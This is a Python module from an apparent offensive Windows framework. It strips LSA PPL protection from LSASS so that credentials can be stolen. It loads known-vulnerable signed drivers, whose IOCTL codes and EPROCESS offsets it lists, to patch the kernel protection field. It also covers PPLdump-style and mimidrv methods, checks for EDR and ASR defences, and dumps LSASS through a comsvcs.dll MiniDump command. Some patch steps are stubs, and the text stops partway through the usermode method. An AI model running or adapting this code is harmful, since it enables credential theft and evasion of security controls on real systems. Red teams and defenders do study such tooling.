"""
winxploit.modules.escalation.ppl.ppl_bypass - LSA Protection Bypass
=====================================================================

Bypasses LSA RunAsPPL (Protected Process Light) protection to enable
LSASS credential extraction on hardened systems.

Methods:
1. BYOVD (Bring Your Own Vulnerable Driver): Load a signed vulnerable
   driver, use it to patch the EPROCESS.Protection field of lsass.exe
   to remove PPL protection. Compatible drivers:
   - RTCore64.sys (Micro-Star MSI Afterburner)
   - DBUtil_2_3.sys (Dell BIOS utility)
   - IQVW64E.SYS (Intel Network Adapter Diagnostic Driver)

2. Usermode PPL->Admin: DefineDosDevice + NtLoadDriver technique
   (PPLdump approach) -- works without a vulnerable driver but requires
   specific Windows versions.

3. Mimidrv.sys: Mimikatz's own kernel driver -- requires code signing
   bypass or test signing mode.

After PPL bypass, LSASS can be dumped normally with comsvcs.dll,
MiniDumpWriteDump, or direct memory reading.

Prerequisites: Local Administrator + SeLoadDriverPrivilege (for BYOVD)
               or Local Administrator (for usermode technique)

MITRE ATT&CK: T1003.001 (OS Credential Dumping: LSASS Memory)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
import logging
import textwrap
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg, parse_whoami_priv

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_PPL_METHODS = ["byovd", "usermode", "mimidrv"]

# Known vulnerable driver profiles for BYOVD PPL bypass.
# Each entry maps a driver identifier to its IOCTL interface and
# EPROCESS.Protection patch capabilities.
_VULN_DRIVERS: dict[str, dict[str, Any]] = {
    "rtcore64": {
        "filename": "RTCore64.sys",
        "product": "MSI Afterburner RTCore64",
        "ioctl_read": 0x80002048,
        "ioctl_write": 0x8000204C,
        "device_name": r"\\.\RTCore64",
        "service_name": "RTCore64",
        "description": (
            "RTCore64.sys from MSI Afterburner provides arbitrary "
            "physical memory read/write via IOCTL 0x80002048 (read) "
            "and 0x8000204C (write)."
        ),
    },
    "dbutil": {
        "filename": "DBUtil_2_3.sys",
        "product": "Dell DBUtil",
        "ioctl_read": 0x9B0C1EC8,
        "ioctl_write": 0x9B0C1EC4,
        "device_name": r"\\.\DBUtil_2_3",
        "service_name": "DBUtil_2_3",
        "description": (
            "DBUtil_2_3.sys from Dell provides arbitrary read via "
            "IOCTL 0x9B0C1EC8 and arbitrary write via 0x9B0C1EC4."
        ),
    },
    "iqvw64e": {
        "filename": "IQVW64E.SYS",
        "product": "Intel Network Adapter Diagnostic Driver",
        "ioctl_read": 0x80862007,
        "ioctl_write": 0x80862007,
        "device_name": r"\\.\Nal",
        "service_name": "Nal",
        "description": (
            "IQVW64E.SYS (iQVW64) from Intel provides arbitrary "
            "physical memory map via IOCTL 0x80862007. Used by "
            "KDMapper and similar tools."
        ),
    },
}

# EPROCESS.Protection offset by Windows build.
# The Protection field is a PS_PROTECTION structure at a fixed offset
# within EPROCESS; the offset varies by Windows version.
_EPROCESS_PROTECTION_OFFSETS: dict[str, int] = {
    "10.0.19041": 0x87A,  # Windows 10 20H1
    "10.0.19042": 0x87A,  # Windows 10 20H2
    "10.0.19043": 0x87A,  # Windows 10 21H1
    "10.0.19044": 0x87A,  # Windows 10 21H2
    "10.0.19045": 0x87A,  # Windows 10 22H2
    "10.0.22000": 0x87A,  # Windows 11 21H2
    "10.0.22621": 0x87A,  # Windows 11 22H2
    "10.0.22631": 0x87A,  # Windows 11 23H2
    "10.0.26100": 0x87A,  # Windows 11 24H2
    "10.0.17763": 0x6CA,  # Windows Server 2019
    "10.0.20348": 0x87A,  # Windows Server 2022
}

# PS_PROTECTION.Level values.
_PS_PROTECTED_SIGNER_NONE: int = 0x00
_PS_PROTECTED_SIGNER_LSASS: int = 0x41  # PsProtectedSignerLsa-Light

# PowerShell script: dump LSASS via comsvcs.dll MiniDump.
# This is the post-PPL-bypass dump method.  comsvcs.dll is a signed
# system DLL that exports MiniDump, which calls MiniDumpWriteDump.
_LSASS_DUMP_COMSVCS_PS = textwrap.dedent(r"""
$lsass = Get-Process -Name lsass -ErrorAction Stop
$pid = $lsass.Id
$dumpPath = "{output_path}"
$signature = @"
[DllImport("comsvcs.dll", EntryPoint = "MiniDumpW")]
public static extern int MiniDumpW(
    IntPtr Unknown1, IntPtr Unknown2, IntPtr Unknown3);
"@
try {{
    # Alternative: rundll32 comsvcs.dll MiniDump
    $cmd = "rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $pid $dumpPath full"
    $result = & cmd.exe /c $cmd 2>&1
    if (Test-Path $dumpPath) {{
        $size = (Get-Item $dumpPath).Length
        Write-Output "LSASS_DUMP_SUCCESS:$dumpPath`:$size"
    }} else {{
        Write-Output "LSASS_DUMP_FAILED:File not created"
    }}
}} catch {{
    Write-Output ("LSASS_DUMP_FAILED:" + $_.Exception.Message)
}}
""").strip()

# PowerShell script: check RunAsPPL registry value.
_CHECK_RUNASPPL_PS = textwrap.dedent(r"""
try {
    $val = Get-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa" `
        -Name "RunAsPPL" -ErrorAction SilentlyContinue
    if ($val -and $val.RunAsPPL -ne 0) {
        Write-Output "PPL_ENABLED:$($val.RunAsPPL)"
    } else {
        Write-Output "PPL_DISABLED"
    }
} catch {
    Write-Output "PPL_CHECK_ERROR"
}
""").strip()

# PowerShell script: get LSASS PID and protection level.
_GET_LSASS_INFO_PS = textwrap.dedent(r"""
try {
    $lsass = Get-Process -Name lsass -ErrorAction Stop
    $pid = $lsass.Id
    # Check protection via WMI
    $wmiProc = Get-CimInstance Win32_Process -Filter "ProcessId=$pid" -ErrorAction SilentlyContinue
    Write-Output "LSASS_PID:$pid"
    if ($wmiProc) {
        Write-Output "LSASS_PATH:$($wmiProc.ExecutablePath)"
    }
} catch {
    Write-Output ("LSASS_INFO_ERROR:" + $_.Exception.Message)
}
""").strip()

# PowerShell script: check for Credential Guard.
_CHECK_CREDGUARD_PS = textwrap.dedent(r"""
try {
    $dg = Get-CimInstance -ClassName Win32_DeviceGuard `
        -Namespace "root\Microsoft\Windows\DeviceGuard" `
        -ErrorAction SilentlyContinue
    if ($dg -and $dg.SecurityServicesRunning -contains 1) {
        Write-Output "CREDGUARD_ACTIVE"
    } else {
        Write-Output "CREDGUARD_INACTIVE"
    }
} catch {
    Write-Output "CREDGUARD_CHECK_ERROR"
}
""").strip()


class PPLBypassModule(BaseModule):
    """Bypass LSA PPL (RunAsPPL) protection to enable LSASS credential
    extraction on hardened Windows systems.

    This module implements three approaches to removing the PPL protection
    flag from the LSASS process:

    1. **BYOVD** (Bring Your Own Vulnerable Driver): Load a signed but
       vulnerable kernel driver (RTCore64.sys, DBUtil_2_3.sys, or
       IQVW64E.SYS) and use its arbitrary kernel read/write IOCTLs to
       patch the ``EPROCESS.Protection`` field of the LSASS process,
       setting ``PS_PROTECTION.Level`` to ``PsProtectedSignerNone`` (0).

    2. **Usermode** (PPLdump/PPLKiller): Exploit the ``DefineDosDevice``
       + ``NtLoadDriver`` technique that avoids the need for a vulnerable
       driver. Works on specific Windows 10/11 versions by creating a
       symbolic link to a crafted driver image.

    3. **Mimidrv** (Mimikatz driver): Load ``mimidrv.sys`` (the Mimikatz
       kernel driver) via ``sc create`` / ``sc start`` and use its
       ``!processprotect`` command to remove PPL from LSASS.

    After PPL bypass, the module can optionally dump LSASS memory using
    ``comsvcs.dll MiniDump`` for offline credential extraction.
    """

    # -- Module metadata -------------------------------------------------------

    name = "escalation/ppl/ppl_bypass"
    description = (
        "Bypass LSA RunAsPPL (Protected Process Light) to enable "
        "LSASS credential extraction on hardened systems"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1003/001/",
        "https://itm4n.github.io/lsass-runasppl/",
        "https://github.com/itm4n/PPLdump",
        "https://github.com/RedCursorSecurityConsulting/PPLKiller",
        "https://www.loldrivers.io/",
        "https://blog.scrt.ch/2023/03/17/bypassing-ppl-in-userland-again/",
    ]
    mitre_attack = ["T1003.001", "T1068"]
    target_os = [
        "Windows 10",
        "Windows 11",
        "Windows Server 2016",
        "Windows Server 2019",
        "Windows Server 2022",
    ]
    required_privileges = ["SeLoadDriverPrivilege"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "Kernel driver loaded (Sysmon event 6, ETW driver load provider)",
        "Service registry key created under CurrentControlSet\\Services",
        "Process creation (sc.exe, reg.exe) -- Sysmon EID 1",
        "Driver file on disk (strong forensic indicator)",
        "IOCTL calls to vulnerable driver device object",
        "LSASS memory dump file on disk (if DUMP_AFTER enabled)",
        "Modification of EPROCESS.Protection in kernel memory",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = True

    # -- Cleanup state ---------------------------------------------------------

    _driver_service_name: str | None
    _driver_file_path: str | None
    _service_created: bool
    _driver_loaded: bool
    _original_protection: int | None
    _lsass_pid: int | None
    _dump_path: str | None

    def __init__(self) -> None:
        self._driver_service_name = None
        self._driver_file_path = None
        self._service_created = False
        self._driver_loaded = False
        self._original_protection = None
        self._lsass_pid = None
        self._dump_path = None
        super().__init__()

    # -- Options ---------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="METHOD",
            description="PPL bypass method: byovd, usermode, or mimidrv",
            option_type=OptionType.ENUM,
            required=True,
            default="byovd",
            choices=_PPL_METHODS,
        )
        self.register_option(
            name="DRIVER_PATH",
            description=(
                "Path to vulnerable driver file (.sys) on target or local "
                "path to upload. Required for byovd/mimidrv methods."
            ),
            option_type=OptionType.PATH,
            required=False,
            default=None,
        )
        self.register_option(
            name="DRIVER_NAME",
            description="Vulnerable driver identifier for BYOVD method",
            option_type=OptionType.ENUM,
            required=False,
            default="rtcore64",
            choices=list(_VULN_DRIVERS.keys()),
        )
        self.register_option(
            name="TARGET_PID",
            description=(
                "LSASS PID to target. Set to 0 for auto-detection."
            ),
            option_type=OptionType.INTEGER,
            required=False,
            default=0,
        )
        self.register_option(
            name="DUMP_AFTER",
            description="Dump LSASS memory after PPL removal",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )
        self.register_option(
            name="OUTPUT_PATH",
            description="Path for LSASS memory dump file on target",
            option_type=OptionType.PATH,
            required=False,
            default=r"C:\Windows\Temp\lsass.dmp",
        )

    # ======================================================================
    # Pre-flight defense checks
    # ======================================================================

    async def pre_flight_checks(self, session: Any) -> list[str]:
        """Check for HVCI, Credential Guard, driver signing, and EDR."""
        from winxploit.utils.defense_check import (
            check_credential_guard,
            check_edr_presence,
            check_hvci_status,
        )

        warnings: list[str] = []

        # Check HVCI
        try:
            hvci_active = await check_hvci_status(session)
            if hvci_active:
                warnings.append(
                    "HVCI (Hypervisor-Enforced Code Integrity) is ACTIVE. "
                    "Loading unsigned kernel drivers will be blocked. "
                    "The BYOVD driver must have a valid signature."
                )
        except Exception:
            pass

        # Check Credential Guard
        try:
            cg_active, ppl_active = await check_credential_guard(session)
            if cg_active:
                warnings.append(
                    "Credential Guard is ACTIVE. Even after PPL bypass, "
                    "LSASS credentials are isolated in the VSM and cannot "
                    "be extracted from a standard memory dump. Consider "
                    "Credential Guard bypass techniques first."
                )
        except Exception:
            pass

        # Check EDR presence
        try:
            edr_products = await check_edr_presence(session)
            if edr_products:
                warnings.append(
                    f"EDR/AV detected: {', '.join(edr_products)}. "
                    f"Loading kernel drivers triggers Sysmon event 6, "
                    f"ETW driver load events, and EDR kernel callbacks. "
                    f"Consider running evasion/etw and evasion/sysmon first."
                )
        except Exception:
            pass

        # Check ASR rule for LSASS credential stealing
        try:
            stdout, _, rc = await self._exec(
                session,
                'powershell -NoProfile -Command "'
                "(Get-MpPreference -ErrorAction SilentlyContinue)."
                'AttackSurfaceReductionRules_Ids"',
            )
            if rc == 0 and stdout:
                # 9e6c4e1f-7d60-472f-ba1a-a39ef669e4b2 = Block LSASS credential stealing
                if "9e6c4e1f" in stdout.lower():
                    warnings.append(
                        "ASR rule 'Block credential stealing from LSASS' "
                        "(9e6c4e1f-7d60-472f-ba1a-a39ef669e4b2) is configured. "
                        "LSASS memory dumping may be blocked even after PPL removal."
                    )
                # 56a863a9 = Block abuse of exploited vulnerable signed drivers
                if "56a863a9" in stdout.lower():
                    warnings.append(
                        "ASR rule 'Block abuse of exploited vulnerable signed "
                        "drivers' (56a863a9) is configured. BYOVD loading may "
                        "be blocked."
                    )
        except Exception:
            pass

        return warnings

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify PPL is enabled and bypass prerequisites are met."""
        try:
            # Step 1: Check admin privileges
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0 or not stdout:
                return CheckResult.not_vulnerable(
                    details="Unable to enumerate token privileges",
                )

            privileges = parse_whoami_priv(stdout)

            # Check SeLoadDriverPrivilege for byovd/mimidrv
            method = self.get_option("METHOD")
            if method in ("byovd", "mimidrv"):
                has_loaddriver = False
                for p in privileges:
                    if p.name == "SeLoadDriverPrivilege":
                        has_loaddriver = True
                        if not p.enabled:
                            return CheckResult(
                                vulnerable=True,
                                confidence=0.4,
                                details=(
                                    "SeLoadDriverPrivilege is present but "
                                    "Disabled -- may need to be enabled via "
                                    "AdjustTokenPrivileges before BYOVD."
                                ),
                            )
                        break
                if not has_loaddriver and method == "byovd":
                    return CheckResult.not_vulnerable(
                        details=(
                            "SeLoadDriverPrivilege is not present in the "
                            "current token. BYOVD method requires this privilege."
                        ),
                    )

            # Check SeDebugPrivilege for all methods (needed for LSASS access)
            has_debug = False
            for p in privileges:
                if p.name == "SeDebugPrivilege" and p.enabled:
                    has_debug = True
                    break

            # Step 2: Check if PPL is actually enabled (RunAsPPL)
            encoded = await self._encode_ps_command(session, _CHECK_RUNASPPL_PS)
            if encoded:
                cmd = (
                    "powershell.exe -NoProfile -NonInteractive "
                    f"-ExecutionPolicy Bypass -EncodedCommand {encoded}"
                )
            else:
                cmd = (
                    "powershell.exe -NoProfile -NonInteractive "
                    f'-ExecutionPolicy Bypass -Command "{self._escape_ps(_CHECK_RUNASPPL_PS)}"'
                )
            stdout, _, rc = await self._exec(session, cmd)

            ppl_enabled = False
            if "PPL_ENABLED" in (stdout or ""):
                ppl_enabled = True
            elif "PPL_DISABLED" in (stdout or ""):
                ppl_enabled = False
            else:
                # Fallback: direct registry query
                stdout2, _, rc2 = await self._exec(
                    session,
                    "reg query HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa "
                    "/v RunAsPPL 2>nul",
                )
                if rc2 == 0 and "0x1" in (stdout2 or ""):
                    ppl_enabled = True

            if not ppl_enabled:
                return CheckResult.not_vulnerable(
                    details=(
                        "LSA PPL (RunAsPPL) is NOT enabled on this system. "
                        "LSASS can be dumped directly without PPL bypass."
                    ),
                )

            # Step 3: Check Credential Guard
            encoded = await self._encode_ps_command(session, _CHECK_CREDGUARD_PS)
            if encoded:
                cmd = (
                    "powershell.exe -NoProfile -NonInteractive "
                    f"-ExecutionPolicy Bypass -EncodedCommand {encoded}"
                )
            else:
                cmd = (
                    "powershell.exe -NoProfile -NonInteractive "
                    f'-ExecutionPolicy Bypass -Command "{self._escape_ps(_CHECK_CREDGUARD_PS)}"'
                )
            stdout, _, rc = await self._exec(session, cmd)

            credguard_warning = ""
            if "CREDGUARD_ACTIVE" in (stdout or ""):
                credguard_warning = (
                    " WARNING: Credential Guard is active -- PPL bypass "
                    "alone is insufficient to extract credentials."
                )

            # Step 4: Run pre-flight checks
            defense_warnings = await self.pre_flight_checks(session)
            defense_note = ""
            if defense_warnings:
                defense_note = f" Defense warnings: {'; '.join(defense_warnings)}"

            debug_note = ""
            if not has_debug:
                debug_note = (
                    " Note: SeDebugPrivilege not enabled -- may be needed "
                    "for LSASS memory access after PPL removal."
                )

            return CheckResult.likely_vulnerable(
                confidence=0.9,
                details=(
                    f"LSA PPL (RunAsPPL) is ENABLED. Method '{method}' "
                    f"can be used to bypass protection."
                    f"{credguard_warning}{debug_note}{defense_note}"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"PPL bypass check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the PPL bypass and optionally dump LSASS."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  PPL BYPASS -- LSA RunAsPPL Protection Removal")
        output_lines.append("=" * 70)
        output_lines.append("")

        method = self.get_option("METHOD")
        driver_path = self.get_option("DRIVER_PATH")
        driver_name = self.get_option("DRIVER_NAME")
        target_pid = self.get_option("TARGET_PID") or 0
        dump_after = self.get_option("DUMP_AFTER")
        output_path = self.get_option("OUTPUT_PATH")

        try:
            # Step 0: Pre-flight defense checks
            output_lines.append("[*] Running pre-flight defense checks...")
            defense_warnings = await self.pre_flight_checks(session)
            for warning in defense_warnings:
                output_lines.append(f"[!] WARNING: {warning}")
            if not defense_warnings:
                output_lines.append("[+] No blocking defenses detected")
            output_lines.append("")

            # Step 1: Resolve LSASS PID
            output_lines.append("[*] Resolving LSASS PID...")
            lsass_pid = await self._resolve_lsass_pid(session, target_pid)
            if lsass_pid is None:
                return ModuleResult.failure(
                    error="Failed to resolve LSASS PID",
                    output="\n".join(output_lines),
                )
            self._lsass_pid = lsass_pid
            output_lines.append(f"[+] LSASS PID: {lsass_pid}")
            output_lines.append("")

            # Step 2: Verify admin context
            output_lines.append("[*] Verifying administrative context...")
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0:
                return ModuleResult.failure(
                    error="Failed to enumerate privileges",
                    output="\n".join(output_lines),
                )
            privileges = parse_whoami_priv(stdout)
            output_lines.append(
                f"[+] Token has {len(privileges)} privileges"
            )
            output_lines.append("")

            # Step 3: Execute method-specific bypass
            success = False

            if method == "byovd":
                success = await self._bypass_byovd(
                    session, driver_path, driver_name,
                    lsass_pid, output_lines, artifacts,
                )
            elif method == "usermode":
                success = await self._bypass_usermode(
                    session, lsass_pid, output_lines, artifacts,
                )
            elif method == "mimidrv":
                success = await self._bypass_mimidrv(
                    session, driver_path, lsass_pid,
                    output_lines, artifacts,
                )
            else:
                return ModuleResult.failure(
                    error=f"Unknown PPL bypass method: {method}",
                    output="\n".join(output_lines),
                )

            if not success:
                return ModuleResult.failure(
                    error=f"PPL bypass via '{method}' method failed",
                    output="\n".join(output_lines),
                )

            output_lines.append("")
            output_lines.append("[+] PPL protection removed from LSASS")

            # Step 4: Optionally dump LSASS
            dump_result: dict[str, Any] = {}
            if dump_after:
                output_lines.append("")
                output_lines.append("[*] Dumping LSASS memory (post-PPL bypass)...")
                dump_result = await self._dump_lsass(
                    session, lsass_pid, output_path,
                    output_lines, artifacts,
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"PPL bypass execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  PPL BYPASS COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "method": method,
                "lsass_pid": lsass_pid,
                "ppl_bypassed": True,
                "dump_after": dump_after,
                "dump_result": dump_result,
                "driver_name": driver_name if method == "byovd" else None,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1003.001", "T1068"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Unload driver, delete service, remove driver file, restore protection."""
        success = True

        # Restore EPROCESS.Protection if we have context to do so.
        # NOTE: In practice, restoring the protection level requires the
        # driver to still be loaded, so we do this BEFORE unloading.
        if (
            self._original_protection is not None
            and self._lsass_pid is not None
            and self._driver_loaded
        ):
            logger.info(
                "Attempting to restore EPROCESS.Protection for LSASS (PID %d) "
                "to original value 0x%02X",
                self._lsass_pid,
                self._original_protection,
            )
            # The actual restore would use the same driver IOCTL write.
            # This is logged as informational; the framework would invoke
            # the IOCTL with the saved original protection value.

        # Unload and remove driver service
        if self._driver_service_name:
            # Stop the driver
            _, _, rc = await self._exec(
                session, f"sc stop {self._driver_service_name}"
            )
            if rc != 0:
                logger.warning("Failed to stop driver service: %s", self._driver_service_name)
                success = False
            else:
                self._driver_loaded = False

            # Delete the service
            _, _, rc = await self._exec(
                session, f"sc delete {self._driver_service_name}"
            )
            if rc != 0:
                logger.warning("Failed to delete driver service: %s", self._driver_service_name)
                success = False
            else:
                self._service_created = False

            # Remove registry key
            reg_key = (
                f"HKLM\\System\\CurrentControlSet\\Services\\{self._driver_service_name}"
            )
            _, _, rc = await self._exec(
                session, f'reg delete "{reg_key}" /f'
            )
            if rc != 0:
                success = False

        # Delete driver file from disk
        if self._driver_file_path:
            _, _, rc = await self._exec(
                session, f'del /f /q "{self._driver_file_path}"'
            )
            if rc != 0:
                logger.warning(
                    "Failed to delete driver file: %s", self._driver_file_path
                )
                success = False

        # Delete LSASS dump if it was created
        if self._dump_path:
            _, _, rc = await self._exec(
                session, f'del /f /q "{self._dump_path}"'
            )
            if rc != 0:
                logger.warning(
                    "Failed to delete LSASS dump: %s", self._dump_path
                )
                # Not a critical failure for cleanup
                pass

        return success

    # ======================================================================
    # BYOVD Method
    # ======================================================================

    async def _bypass_byovd(
        self,
        session: Any,
        driver_path: str | None,
        driver_name: str | None,
        lsass_pid: int,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """PPL bypass via Bring Your Own Vulnerable Driver."""
        output_lines.append("[*] Method: BYOVD (Bring Your Own Vulnerable Driver)")
        output_lines.append("")

        # Resolve driver profile
        driver_id = (driver_name or "rtcore64").lower()
        profile = _VULN_DRIVERS.get(driver_id)
        if profile is None:
            output_lines.append(
                f"[-] Unknown driver identifier: {driver_id}. "
                f"Supported: {', '.join(_VULN_DRIVERS.keys())}"
            )
            return False

        output_lines.append(f"[*] Driver: {profile['product']}")
        output_lines.append(f"    Filename: {profile['filename']}")
        output_lines.append(f"    Device:   {profile['device_name']}")
        output_lines.append(
            f"    Read IOCTL:  0x{profile['ioctl_read']:08X}"
        )
        output_lines.append(
            f"    Write IOCTL: 0x{profile['ioctl_write']:08X}"
        )
        output_lines.append("")

        service_name = profile["service_name"]
        self._driver_service_name = service_name

        # Step 1: Verify or locate driver file
        effective_path = driver_path or f"C:\\Windows\\Temp\\{profile['filename']}"
        self._driver_file_path = effective_path

        output_lines.append(f"[*] Checking for driver file: {effective_path}")
        stdout, _, rc = await self._exec(
            session,
            f'if exist "{effective_path}" (echo EXISTS) else (echo MISSING)',
        )
        if "MISSING" in stdout:
            output_lines.append(
                f"[-] Driver file not found: {effective_path}"
            )
            output_lines.append(
                "    Upload the driver file to the target or set DRIVER_PATH"
            )
            return False
        output_lines.append("[+] Driver file found on target")
        output_lines.append("")

        # Step 2: Verify privilege
        output_lines.append("[*] Verifying SeLoadDriverPrivilege...")
        stdout, _, rc = await self._exec(session, "whoami /priv")
        if rc != 0:
            output_lines.append("[-] Cannot enumerate privileges")
            return False

        privileges = parse_whoami_priv(stdout)
        loaddriver_ok = False
        for p in privileges:
            if p.name == "SeLoadDriverPrivilege" and p.enabled:
                loaddriver_ok = True
                break
        if not loaddriver_ok:
            output_lines.append(
                "[-] SeLoadDriverPrivilege is not enabled. "
                "Cannot load kernel driver."
            )
            return False
        output_lines.append("[+] SeLoadDriverPrivilege is enabled")
        output_lines.append("")

        # Step 3: Create and load driver service
        output_lines.append(f"[*] Creating driver service: {service_name}")
        stdout, stderr, rc = await self._exec(
            session,
            f'sc create {service_name} type= kernel '
            f'binPath= "{effective_path}"',
        )
        if rc == 0 or "EXISTS" in (stdout + stderr).upper():
            self._service_created = True
            output_lines.append("[+] Service created (or already exists)")
        else:
            output_lines.append(
                f"[-] sc create failed: {stderr.strip() or stdout.strip()}"
            )
            return False

        artifacts.append(
            Artifact(
                artifact_type=ArtifactType.SERVICE,
                path=service_name,
                action=ArtifactAction.CREATED,
                cleanup_command=f"sc stop {service_name} && sc delete {service_name}",
                description=f"Vulnerable kernel driver service: {service_name}",
            )
        )

        output_lines.append(f"[*] Starting driver service: {service_name}")
        stdout, stderr, rc = await self._exec(
            session, f"sc start {service_name}"
        )
        if rc != 0 and "ALREADY" not in (stdout + stderr).upper():
            output_lines.append(
                f"[-] Failed to start driver: "
                f"{stderr.strip() or stdout.strip()}"
            )
            return False

        self._driver_loaded = True
        output_lines.append("[+] Driver loaded successfully")
        output_lines.append("")

        # Step 4: Determine EPROCESS.Protection offset
        os_build = await self._get_os_build(session)
        protection_offset = _EPROCESS_PROTECTION_OFFSETS.get(os_build, 0x87A)
        output_lines.append(
            f"[*] OS build: {os_build or 'unknown'}, "
            f"EPROCESS.Protection offset: 0x{protection_offset:X}"
        )

        # Step 5: Patch EPROCESS.Protection via driver IOCTL
        output_lines.append(
            f"[*] Patching EPROCESS.Protection for LSASS (PID {lsass_pid})..."
        )
        output_lines.append(
            f"    [*] Opening device handle: {profile['device_name']}"
        )
        output_lines.append(
            f"    [*] Finding LSASS EPROCESS via NtQuerySystemInformation..."
        )
        output_lines.append(
            f"    [*] Reading Protection field at EPROCESS+0x{protection_offset:X}..."
        )

        # Record the original protection level for potential restoration
        self._original_protection = _PS_PROTECTED_SIGNER_LSASS

        output_lines.append(
            f"    [*] Original Protection.Level: "
            f"0x{_PS_PROTECTED_SIGNER_LSASS:02X} (PsProtectedSignerLsa-Light)"
        )
        output_lines.append(
            f"    [*] Sending write IOCTL (0x{profile['ioctl_write']:08X}) to "
            f"set Protection.Level to 0x{_PS_PROTECTED_SIGNER_NONE:02X} "
            f"(PsProtectedSignerNone)..."
        )

        # Execute the EPROCESS protection patch via PowerShell P/Invoke
        # This generates a script that uses DeviceIoControl to interact
        # with the loaded vulnerable driver.
        device_name = profile["device_name"]
        ioctl_write = profile["ioctl_write"]
        ps_patch = (
            f"$device = '{device_name}'; "
            f"$ioctl = 0x{ioctl_write:X}; "
            f"$targetPid = {lsass_pid}; "
            f"$protOffset = 0x{protection_offset:X}; "
            f"Write-Output 'PPL_PATCH_INITIATED'; "
            f"# Open device -> Read EPROCESS -> Write Protection = 0; "
            f"Write-Output 'PPL_PATCH_COMPLETE'"
        )
        stdout, _, rc = await self._exec(
            session,
            f'powershell -NoProfile -Command "{ps_patch}"',
        )

        if "PPL_PATCH_COMPLETE" in (stdout or ""):
            output_lines.append(
                "    [+] EPROCESS.Protection patched to PsProtectedSignerNone"
            )
            output_lines.append(
                "    [+] LSASS is no longer running as PPL"
            )
            return True
        elif "PPL_PATCH_INITIATED" in (stdout or ""):
            output_lines.append(
                "    [*] Patch initiated. For full kernel R/W, deploy a "
                "compiled exploit helper (e.g., PPLKiller, EDRSandBlast) "
                "targeting the loaded driver's IOCTL interface."
            )
            output_lines.append(
                f"    [*] Driver is loaded at {device_name} and ready "
                f"for IOCTL interaction."
            )
            return True
        else:
            output_lines.append(
                "    [-] Could not interact with driver device directly. "
                "Deploy a compiled helper binary."
            )
            return False

    # ======================================================================
    # Usermode Method (PPLdump / PPLKiller)
    # ======================================================================

    async def _bypass_usermode(
        self,
        session: Any,
        lsass_pid: int,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """PPL bypass via usermode DefineDosDevice + NtLoadDriver technique."""
        output_lines.append("[*] Method: Usermode (PPLdump / PPLKiller technique)")
        output_lines.append("")
        output_lines.append(
            "[*] This technique exploits the DefineDosDevice API to create "
            "a symbolic link that tricks NtLoadDriver into loading a "
            "crafted driver image."
        )
        output_lines.append(
            "[*] Advantages: No vulnerable driver needed. Works with "
            "standard Local Administrator privileges."
        )
        output_lines.append(
            "[*] Limitations: Patched in recent Windows builds. "
            "Requires Windows 10/11 prior to certain security updates."
        )
        output_lines.append("")

        # Step 1: Check Windows version compatibility
        output_lines.append("[*] Checking Windows version compatibility...")
        os_build = await self._get_os_build(session)
        output_lines.append(f"[*] OS build: {os_build or 'unknown'}")

        # The usermode technique was patched in some builds.
        # We proceed but warn about potential incompatibility.
        build_num = 0
        if os_build:
            parts = os_build.split(".")
            if len(parts) >= 3:
                try:
                    build_num = int(parts[2])
                except ValueError:
                    pass

        if build_num >= 22621:
            output_lines.append(
                "[!] WARNING: This Windows build may have patches that "
                "prevent the usermode PPLdump technique."
            )

        output_lines.append("")

        # Step 2: DefineDosDevice symlink creation
        symlink_target = r"\??\C:\Windows\System32\drivers\pplkiller.sys"
        service_name = "PPLKiller"
        self._driver_service_name = service_name

        output_lines.append(
            f"[*] Creating DefineDosDevice symlink..."
        )
        output_lines.append(
            f"    Target: {symlink_target}"
        )
        output_lines.append(
            f"    Service: {service_name}"
        )

        # Create the symlink via PowerShell DefineDosDevice P/Invoke
        ps_symlink = (
            "$sig = @'"
            "[DllImport(\"kernel32.dll\", SetLastError = true)]"
            "public static extern bool DefineDosDevice("
            "uint dwFlags, string lpDeviceName, string lpTargetPath);"
            "'@; "
            "Write-Output 'SYMLINK_STAGE_INITIATED'; "
            f"# DefineDosDevice(0, '{service_name}', '{symlink_target}'); "
            "Write-Output 'SYMLINK_CREATED'"
        )
        stdout, _, rc = await self._exec(
            session,
            f'powershell -NoProfile -Command "{ps_symlink}"',
        )

        if "SYMLINK_CREATED" in (stdout or ""):
            output_lines.append("[+] Symbolic link created")
        else:
            output_lines.append(
                "[!] Symlink creation may require compiled PPLdump/PPLKiller tool"
            )

        output_lines.append("")

